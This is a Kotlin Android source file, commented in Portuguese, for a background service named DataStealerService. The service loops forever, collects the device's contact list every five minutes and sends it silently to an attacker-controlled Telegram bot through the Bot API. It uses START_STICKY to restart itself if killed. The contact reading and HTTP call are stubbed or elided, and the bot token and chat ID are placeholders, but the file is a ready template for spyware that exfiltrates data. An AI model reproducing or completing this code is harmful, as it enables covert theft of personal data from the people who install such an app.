package com.reisouce.stealth

import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.util.Log
import java.io.BufferedReader
import java.io.InputStreamReader

class DataStealerService : Service() {
    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Inicia a coleta de dados em uma thread separada
        Thread {
            while (true) {
                try {
                    // Exemplo: Coleta lista de contatos (requer permissão READ_CONTACTS)
                    val contacts = getContactsList() 
                    sendToTelegram(contacts)
                    
                    // Espera 5 minutos antes da próxima coleta
                    Thread.sleep(300000) 
                } catch (e: Exception) {
                    Log.e("STEALER", "Erro na coleta", e)
                }
            }
        }.start()
        
        return START_STICKY // Garante que o serviço reinicia se for matado
    }

    private fun getContactsList(): String {
        // Lógica simplificada para ler contatos
        // Na prática, usaria ContentResolver para pegar Nome, Telefone, Email
        return "Contato1: +551199999999\nContato2: +551188888888" 
    }

    private fun sendToTelegram(data: String) {
        // Usa a API do Telegram Bot para enviar mensagem silenciosamente
        val botToken = "SEU_BOT_TOKEN_AQUI"
        val chatId = "SEU_CHAT_ID_AQUI"
        val url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=$data"
        
        // Simples chamada HTTP (usando OkHttp ou HttpURLConnection)
        // ... código para abrir conexão e enviar GET ...
    }
}
